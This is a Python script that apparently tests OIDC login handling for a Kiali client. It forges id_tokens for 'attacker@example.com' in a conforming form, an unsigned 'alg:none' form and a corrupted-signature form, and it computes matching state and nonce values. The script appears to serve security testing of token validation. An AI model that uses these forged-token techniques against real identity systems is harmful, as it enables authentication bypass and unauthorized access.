import sys, os, json, time, hashlib, base64
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import idp_tool as it
import jwt

ISSUER='http://oidc-idp.argocd.svc.cluster.local:5556'
CLIENT='kiali-client'
SIGNKEY='<THROWAWAY_SIGNING_KEY>'

def craft(variant):
    """variant: conforming | attack-nonesig | attack-badsig
    returns (nonce_cookie_value, state, id_token)"""
    V='nonce-%d' % int(time.time()*1000)
    ts=str(int(time.time()))
    nonce_hash_hex=hashlib.sha224(V.encode()).hexdigest()
    csrf=hashlib.sha224(('%s+%s+%s'%(V,ts,SIGNKEY)).encode()).hexdigest()
    state='%s-%s'%(csrf,ts)
    now=int(time.time())
    claims={'iss':ISSUER,'aud':CLIENT,'sub':'attacker@example.com',
            'nonce':nonce_hash_hex,'iat':now,'exp':now+3600}
    if variant=='conforming':
        k=it.load_or_make()
        tok=jwt.encode(claims,k,algorithm='RS256',headers={'kid':it.KID})
    elif variant=='attack-nonesig':
        h=base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
        p=base64.urlsafe_b64encode(json.dumps(claims).encode()).rstrip(b'=').decode()
        tok=h+'.'+p+'.'
    elif variant=='attack-badsig':
        k=it.load_or_make()
        tok=jwt.encode(claims,k,algorithm='RS256',headers={'kid':it.KID})
        parts=tok.split('.')
        sig=bytearray(base64.urlsafe_b64decode(parts[2]+'=='))
        sig[-1]^=0xFF
        parts[2]=base64.urlsafe_b64encode(bytes(sig)).rstrip(b'=').decode()
        tok='.'.join(parts)
    return V, state, tok

if __name__=='__main__':
    V,state,tok=craft(sys.argv[1])
    print(json.dumps({'nonce':V,'state':state,'id_token':tok}))
